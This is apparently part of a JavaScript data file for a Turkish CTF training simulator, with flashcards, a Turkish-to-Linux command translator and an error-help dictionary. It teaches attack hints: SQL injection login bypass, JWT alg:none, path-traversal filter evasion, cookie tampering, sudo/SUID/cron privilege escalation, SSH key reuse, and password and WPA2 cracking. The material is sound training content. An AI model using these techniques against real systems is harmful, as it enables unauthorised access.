 {id:'f09',f:'Sezar\'da kaç anahtar denenir?',b:'25 (alfabe 26). Kaba kuvvet bedava: caesar -b.',t:'kripto'},
 {id:'f10',f:'ROT13\'ün özelliği?',b:'13 kaydırmalı Sezar; kendi tersidir (iki kez uygula = orijinal).',t:'kripto'},
 {id:'f11',f:'Atbash nedir?',b:'Ayna alfabesi: A↔Z, B↔Y. Anahtarsız, tek eşleme.',t:'kripto'},
 {id:'f12',f:'XOR\'un sihirli özelliği?',b:'Kendi kendinin tersi: C ⊕ K = P. Aynı anahtarla iki kez = orijinal.',t:'kripto'},
 {id:'f13',f:'Tek bayt XOR anahtar uzayı?',b:'256 (0x00-0xFF). xor -b hepsini dener, okunabilir olanı süzer.',t:'kripto'},
 {id:'f14',f:'Bilinen-plaintext XOR kestirmesi?',b:'İlk şifreli bayt ⊕ bilinen ilk karakter (\'S\'=0x53) = anahtar baytı.',t:'kripto'},
 {id:'f15',f:'Kodlama ≠ şifreleme ≠ hash?',b:'Kodlama anahtarsız biçim (b64); şifreleme anahtarlı gizleme; hash tek yönlü özet.',t:'kripto'},
 {id:'f16',f:'PNG imza baytları?',b:'89 50 4E 47 (.PNG). ZIP: 50 4B 03 04. JPEG: FF D8 FF. ELF: 7F 45 4C 46.',t:'stego'},
 {id:'f17',f:'LSB neden gizlemeye uygun?',b:'En anlamsız bit rengi 1/255 değiştirir — göz ayırt edemez. zsteg tarar.',t:'stego'},
 {id:'f18',f:'Stego araç sırası?',b:'file → exiftool → strings → binwalk → zsteg. Ucuzdan pahalıya.',t:'stego'},
 {id:'f19',f:'binwalk -e ne yapar?',b:'Gömülü dosya imzalarını tarar ve çıkarır (PNG içi ZIP gibi).',t:'stego'},
 {id:'f20',f:'steghide parolası nerede aranır?',b:'EXIF Comment, strings çıktısı, görev metni, dosya adı. İpucu avı!',t:'stego'},
 {id:'f21',f:'EXIF neden mahremiyet riski?',b:'GPS/kamera/tarih taşır. exiftool -all= ile temizlenir.',t:'stego'},
 {id:'f22',f:'Web\'de ilk 30 saniye?',b:'Kaynak kodu (yorumlar) + robots.txt + JS dosyaları + yedek adları (.bak).',t:'web'},
 {id:'f23',f:'robots.txt güvenlik midir?',b:'Hayır — gizli yolları ifşa eden harita. Disallow satırlarını oku.',t:'web'},
 {id:'f24',f:'admin=false çerezi riski?',b:'İstemcideki her şey değiştirilebilir. Yetki sunucuda doğrulanmalı.',t:'web'},
 {id:'f25',f:'.bak dosyası neden tehlikeli?',b:'PHP olarak çalışmaz, düz metin iner → kaynak + hardcoded sırlar.',t:'web'},
 {id:'f26',f:'HTTP durum kodları: 200/403/404/401?',b:'200 tamam, 403 yasak (yetki), 404 yok, 401 kimlik doğrulama gerekli.',t:'web'},
 {id:'f27',f:'IDOR testi nasıl yapılır?',b:'Nesne IDsini değiştir (1042→1); sahiplik kontrolü yoksa başkasının verisi gelir.',t:'web'},
 {id:'f28',f:'Mass Assignment nedir?',b:'JSON\'a isAdmin:true ekleyince sunucu modele yazıyorsa: istemci yetki belirleyemez.',t:'web'},
 {id:'f29',f:'JWT\'nin üç bölümü?',b:'header.payload.imza (base64url). Payload şifreli DEĞİL; güven imzadadır.',t:'web'},
 {id:'f30',f:'alg:none saldırısı?',b:'Header alg=none + boş imza; sunucu kabul ediyorsa imza kontrolü atlanır.',t:'web'},
 {id:'f31',f:'....// neden ../ filtresini atlatır?',b:'İçindeki ../ silinince geriye ../ kalır. Tek geçişli kara liste klasiği.',t:'web'},
 {id:'f32',f:'admin\'-- SQLi\'de -- ne yapar?',b:'SQL satır yorumu: parola koşulu yorum olur, giriş atlatılır.',t:'web'},
 {id:'f33',f:'SQLi/XSS/CmdI ortak kök neden?',b:'Veri ile kodun karışması. Savunma: parametreli sorgu / çıktı kodlama / shell\'e girdi sokmama.',t:'web'},
 {id:'f34',f:'PCAP\'te flag nerede aranır?',b:'Açık metin HTTP/FTP/Telnet: POST gövdeleri, USER/PASS satırları.',t:'ag'},
 {id:'f35',f:'tshark -Y http ne yapar?',b:'Görüntü filtresi: sadece HTTP paketlerini listeler.',t:'ag'},
 {id:'f36',f:'8080 portu neden ilginç?',b:'http-alt: unutulmuş yönetim panellerinin evidir. curl ile çal.',t:'ag'},
 {id:'f37',f:'OSINT pivot zinciri?',b:'WHOIS → e-posta → kullanıcı adı → sosyal/GitHub → paste. Her bulgu sonrakinin anahtarı.',t:'ag'},
 {id:'f38',f:'TCP 3-Way Handshake?',b:'SYN → SYN-ACK → ACK. Bağlantı kurulur; sonra HTTP GET.',t:'ag'},
 {id:'f39',f:'DNS ne yapar?',b:'Alan adını IP\'ye çevirir. Genelde UDP 53.',t:'ag'},
 {id:'f40',f:'Yaygın portlar: 21/22/80/443/445?',b:'FTP / SSH / HTTP / HTTPS / SMB.',t:'ag'},
 {id:'f41',f:'Buffer overflow hedefi?',b:'Dönüş adresi. 64 tampon + 8 RBP = 72 offset; ret2win.',t:'pwn'},
 {id:'f42',f:'EIP=41414141 ne demek?',b:'Dönüş adresi \'AAAA\' (0x41) ile ezildi — kontrol saldırganda.',t:'pwn'},
 {id:'f43',f:'Stack mitigasyonları?',b:'Canary (yakala), NX (stack\'te kod çalıştırma), ASLR (adres rastgeleleme).',t:'pwn'},
 {id:'f44',f:'sudo -l neden ilk komut?',b:'İzinli root komutlarını gösterir; NOPASSWD + find -exec = root shell.',t:'red'},
 {id:'f45',f:'SUID nasıl bulunur?',b:'find / -perm -4000. Root sahibi SUID ikili = yetki yükseltme adayı.',t:'red'},
 {id:'f46',f:'Yazılabilir cron betiği saldırısı?',b:'Root\'un çalıştırdığı betiğe komut ekle → bekle → root senin komutunu işletsin.',t:'red'},
 {id:'f47',f:'Hydra neden gürültülü?',b:'Her deneme sunucuya bağlanır → auth.log + IPS alarmı. Çevrimdışı john sessizdir.',t:'red'},
 {id:'f48',f:'SSH anahtarı nerede unutulur?',b:'~/.ssh/id_rsa (gizli!). ls -a alışkanlığı; ssh -i ile parolasız geçiş.',t:'red'},
 {id:'f49',f:'Salt neden kırma maliyetini artırır?',b:'Aynı parola farklı hash → hazır tablo çöker; her aday için ayrı hesap gerekir.',t:'red'},
 {id:'f50',f:'WPA2\'de parola havada gider mi?',b:'Gitmez; 4-Way Handshake doğrulaması yakalanır → çevrimdışı sözlük (aircrack-ng).',t:'red'},
 {id:'f51',f:'APK\'da ilk bakılan iki dosya?',b:'AndroidManifest.xml (exported!) + res/values/strings.xml (gömülü anahtar!).',t:'mobil'},
 {id:'f52',f:'exported="true" riski?',b:'Bileşen dış intent\'e açık; yetki kontrolü yoksa backdoor.',t:'mobil'},
 {id:'f53',f:'Git\'te silinen sır neden kalır?',b:'Commit\'ler değişmez; git show eski diff\'te - satırı olarak durur. Rotate şart.',t:'mobil'},
 {id:'f54',f:'SPF/DKIM fail ne söyler?',b:'Gönderen IP yetkisiz / imza doğrulanmıyor → taklit sinyali. Zincirle karar ver.',t:'blue'},
 {id:'f55',f:'İyi YARA kuralı?',b:'Zararlıya özgü desen kombinasyonu + zararlı/temiz test seti doğrulaması.',t:'blue'},
 {id:'f56',f:'Kod audit kırmızı bayrakları?',b:'Hardcoded sır, SQL birleştirme, eval(girdi), yayında debug endpoint.',t:'blue'},
 {id:'f57',f:'MITRE ATT&CK nedir?',b:'Saldırgan taktik/teknik bilgi tabanı; bulguları ortak dile çevirir (T1566 Phishing...).',t:'blue'},
 {id:'f58',f:'Write-up\'ın üç parçası?',b:'Metodoloji (neden), komutlar (nasıl), savunma dersi (kapatma).',t:'terminal'}
];

/* ---- Türkçe → Linux çevirici niyetleri ---- */
const INTENTS=[
 {id:'i1',label:'Gizli dosyaları gör',cmd:'ls -a',desc:'UNIX\'te adı nokta ile başlayan dosya/klasörler normal listede görünmez.',flags:[['-a','all: gizli (nokta önekli) girdileri de listeler']]},
 {id:'i2',label:'Ayrıntılı listele (izinler, boyut)',cmd:'ls -l',desc:'İzinler, sahip, boyut — yetki yükseltme keşfinin temeli.',flags:[['-l','long: ayrıntılı biçim']]},
 {id:'i3',label:'Dosyada metin ara',cmd:'grep {desen} {dosya}',desc:'Desenle eşleşen satırları getirir. Flag biçimini desen yap: SIBER.',flags:[['-i','büyük/küçük harf duyarsız'],['-r','özyinelemeli (dizinlerde)']],params:[['desen','SIBER'],['dosya','gunluk.txt']]},
 {id:'i4',label:'Klasördeki TÜM dosyalarda ara',cmd:'grep -r {desen} {dizin}',desc:'Alt klasörler dahil tüm ağacı tarar — samanlıktaki iğne.',flags:[['-r','recursive: alt dizinlere iner']],params:[['desen','SIBER'],['dizin','/arsiv']]},
 {id:'i5',label:'Base64 çöz',cmd:'base64 -d {dosya}',desc:'Kodlama gizlilik değildir; -d decode (çöz) bayrağıdır.',flags:[['-d','decode: çöz (ters yön)']],params:[['dosya','kod.txt']]},
 {id:'i6',label:'Base64 kodla',cmd:'base64 {metin}',desc:'Metni Base64\'e çevirir (taşınabilir biçim).',flags:[],params:[['metin','SIBER']]},
 {id:'i7',label:'Hex çöz',cmd:'hex -d {dosya}',desc:'16\'lık tabanı metne çevirir.',flags:[['-d','decode']],params:[['dosya','cipher.hex']]},
 {id:'i8',label:'Sezar şifresini kır (tüm anahtarlar)',cmd:'caesar -b {dosya}',desc:'25 kaydırmayı dener, SIBER içeren satırı ★ ile işaretler.',flags:[['-b','brute: tüm anahtar uzayı']],params:[['dosya','mesaj.txt']]},
 {id:'i9',label:'XOR kır (tek bayt anahtar)',cmd:'xor -b {dosya}',desc:'256 anahtarı dener; okunabilir sonuçları süzer.',flags:[['-b','brute: 256 anahtar']],params:[['dosya','cipher.hex']]},
 {id:'i10',label:'XOR çöz (bilinen anahtar)',cmd:'xor -k {anahtar} {dosya}',desc:'Anahtar hex (5a) veya karakter (A) olabilir.',flags:[['-k','key: anahtar']],params:[['anahtar','5a'],['dosya','cipher.hex']]},
 {id:'i11',label:'Dosyanın gerçek türünü öğren',cmd:'file {dosya}',desc:'Uzantı yalan söyler; imza baytları söylemez.',flags:[],params:[['dosya','belge.pdf']]},
 {id:'i12',label:'Okunabilir metinleri çıkar',cmd:'strings {dosya}',desc:'İkili verideki düz metin — en ucuz kontrol.',flags:[],params:[['dosya','program.bin']]},
 {id:'i13',label:'Gömülü dosyaları çıkar',cmd:'binwalk -e {dosya}',desc:'İmza tarar, gömülü arşivi klasöre açar.',flags:[['-e','extract: çıkar']],params:[['dosya','foto.png']]},
 {id:'i14',label:'Metadata (EXIF) oku',cmd:'exiftool {dosya}',desc:'Kamera, GPS, yorum — parola ipucu burada olabilir.',flags:[],params:[['dosya','manzara.jpg']]},
 {id:'i15',label:'Parolayla gömülü veri çıkar',cmd:'steghide extract -p {parola} {dosya}',desc:'Parola EXIF/strings/görev metninde aranır.',flags:[['-p','passphrase: parola']],params:[['parola','gunbatimi'],['dosya','manzara.jpg']]},
 {id:'i16',label:'Paketleri listele',cmd:'tshark -r {dosya}',desc:'PCAP yakalamasını okur; -Y ile filtrele.',flags:[['-r','read: dosyadan oku'],['-Y','görüntü filtresi (http/ftp/dns)']],params:[['dosya','trafik.pcap']]},
 {id:'i17',label:'Web sayfası getir',cmd:'curl {url}',desc:'Ham HTML — yorumlar dahil. -i başlıkları da gösterir.',flags:[['-i','başlıkları göster'],['-b','çerez gönder'],['-d','POST verisi']],params:[['url','http://hedef.local/']]},
 {id:'i18',label:'Çerez değiştirerek istek at',cmd:'curl -b "admin=true" {url}',desc:'İstemcideki çerez değiştirilebilir — yetki sunucuda doğrulanmalı.',flags:[['-b','cookie: çerez gönder']],params:[['url','http://hedef.local/gizli-panel']]},
 {id:'i19',label:'Ada göre dosya ara',cmd:'find / -name "{glob}"',desc:'İçeriğe değil ada bakar. *.txt, *.key...',flags:[['-name','ad deseni'],['-perm -4000','SUID dosyaları']],params:[['glob','*.key']]},
 {id:'i20',label:'Boru hattıyla süz',cmd:'cat {dosya} | grep SIBER',desc:'Oku → süz. Küçük araçlar zincirlenir.',flags:[],params:[['dosya','gunluk.txt']]},
 {id:'i21',label:'Hash kır (sözlük)',cmd:'john --wordlist={sozluk} {dosya}',desc:'Sözlük adaylarının hash\'i hesaplanır, hedefle karşılaştırılır.',flags:[['--wordlist','sözlük dosyası']],params:[['sozluk','rockyou-mini.txt'],['dosya','hashes.txt']]},
 {id:'i22',label:'Port tara',cmd:'nmap {hedef}',desc:'Açık kapılar = yüzey. -sS sessiz, -A gürültülü.',flags:[['-sS','SYN taraması (düşük iz)'],['-A','agresif (YÜKSEK gürültü)']],params:[['hedef','10.0.0.5']]},
 {id:'i23',label:'Yetki yükseltme keşfi',cmd:'sudo -l',desc:'Hangi komutları root çalıştırabilirim? NOPASSWD ara.',flags:[['-l','list: izinli komutlar']]},
 {id:'i24',label:'SUID dosyaları bul',cmd:'find / -perm -4000',desc:'Root yetkisiyle çalışan ikililer — GTFOBins adayı.',flags:[['-perm -4000','SUID biti']]},
 {id:'i25',label:'Satır say / ilk satırlar',cmd:'wc -l {dosya}',desc:'Boyutu ölç, biçimi gör: head -n 5.',flags:[['-l','line: satır sayısı']],params:[['dosya','gunluk.txt']]},
 {id:'i26',label:'Çıktıyı dosyaya yaz',cmd:'strings {dosya} > cikti.txt',desc:'> yazar, >> ekler. Boru hattıyla birleşir.',flags:[],params:[['dosya','resim.png']]}
];

/* ---- dostane hata sözlüğü ---- */
const ERRDICT=[
 {re:/komut bulunamadı/,why:'Shell bu adı tanımıyor. Yazım hatası olabilir veya komut bu ortamda yok.',fix:'help ile komutları listele; TAB tamamla; man <komut> kılavuz açar.'},
 {re:/dosya yok|böyle bir dosya\/dizin yok|dizin yok/,why:'Yol yanlış veya dosya başka dizinde. Bulunduğun yer: pwd.',fix:'ls ile mevcut girdileri gör; gizli dosya mı? ls -a. TAB ile dosya adı tamamla.'},
 {re:/bir dizin \(-r kullan\)|bir dizin/,why:'cat/grep klasör okuyamaz; klasörün İÇİNDEKİ dosyalar okunur.',fix:'cd ile gir + ls, veya grep -r ile özyinelemeli ara.'},
 {re:/Erişim reddedildi|permission denied/,why:'Dosya yalnızca root okunabilir. Düşük yetkidesin.',fix:'Yetki yükseltme: sudo -l, find / -perm -4000, cat /etc/crontab.'},
 {re:/geçersiz kodlama|çözülemedi/,why:'Girdi bu kodlama türünde değil. Karakter seti uyuşmuyor.',fix:'Tanıma: b64 (A-Za-z0-9+/=), hex (0-9a-f çift), mors (.-/). Araçlar > Reçete > Otomatik Tanı.'},
 {re:/could not extract/,why:'steghide parolası yanlış. Parola tahmini değil ipucu avı gerekir.',fix:'exiftool <dosya> → Comment; strings; görev metni. Parola orada saklı.'},
 {re:/403/,why:'Sunucu yetki istiyor: çerez, başlık veya rol eksik/yanlış.',fix:'Yanıt metnini oku — sebep genelde yazılı. curl -b ile çerez, -H ile başlık değiştir.'},
 {re:/404/,why:'Yol bulunamadı. Adres yanlış veya kaynak taşınmış.',fix:'robots.txt ve kaynak yorumlarına bak; /api/dokuman gibi dizinleri dene.'},
 {re:/Çözümlenemedi/,why:'Bu adres simülasyonda yok. Gerçek internete çıkılmaz.',fix:'Hedef adresleri brifingde/beni_oku.txt içinde. http://hedef.local gibi.'},
 {re:/geçerli bir pcap değil/,why:'tshark -r ile OKUNACAK dosya bir yakalama değil.',fix:'tshark -r trafik.pcap — dosya adını ls ile doğrula.'},
 {re:/sözlük/,why:'john/hashcat/aircrack sözlük dosyası ister.',fix:'-w rockyou-mini.txt veya --wordlist=rockyou-mini.txt. ls ile sözlüğü gör.'},
 {re:/handshake/,why:'aircrack kırılacak handshake yakalaması ister.',fix:'Önce airodump-ng --bssid ... --write capture wlan0; wait 30 veya deauth.'},
 {re:/sudoers/,why:'Bu komut sudo ile root çalıştırılamıyor.',fix:'sudo -l → izinli komut listesi. NOPASSWD find varsa -exec yolu.'},
 {re:/publickey/,why:'SSH parola kabul etmiyor; anahtar istiyor.',fix:'ls -a ~/.ssh → id_rsa. ssh -i <anahtar> user@host.'},
 {re:/arşiv ŞİFRELİ|parola gerekli/,why:'ZIP parolayla korunuyor.',fix:'Hash kır: john --wordlist=rockyou-mini.txt hashes.txt → unzip -p <parola>.'},
 {re:/kullanım:/,why:'Komutun beklediği argüman biçimi farklı.',fix:'man <komut> ile doğru kullanımı ve örneği gör.'},
 {re:/Segmentation fault/,why:'Taşma oldu ama dönüş adresi rastgele ezildi (AAAA).',fix:'Offset hesapla: 64 tampon + 8 RBP = 72. ./zayif.bin --payload 72. Stack paneli canlı gösterir.'},
 {re:/Offset yanlış/,why:'Payload offseti 72 değil.',fix:'Tampon 64 bayt + kayıtlı RBP 8 bayt = 72. --payload 72.'},
 {re:/çalıştırılabilir değil/,why:'./ ile çalıştırma yalnızca exec işaretli dosyalarda geçerli.',fix:'strings ile dosyayı incele; kullanım satırını oku.'},
 {re:/bu ortamda taranabilir hedef yok|kablosuz arayüz yok|depo yok/,why:'Bu komut bu görevin ortamında desteklenmiyor.',fix:'Görev brifingindeki araçları kullan; help ile mevcut komutları gör.'}
];
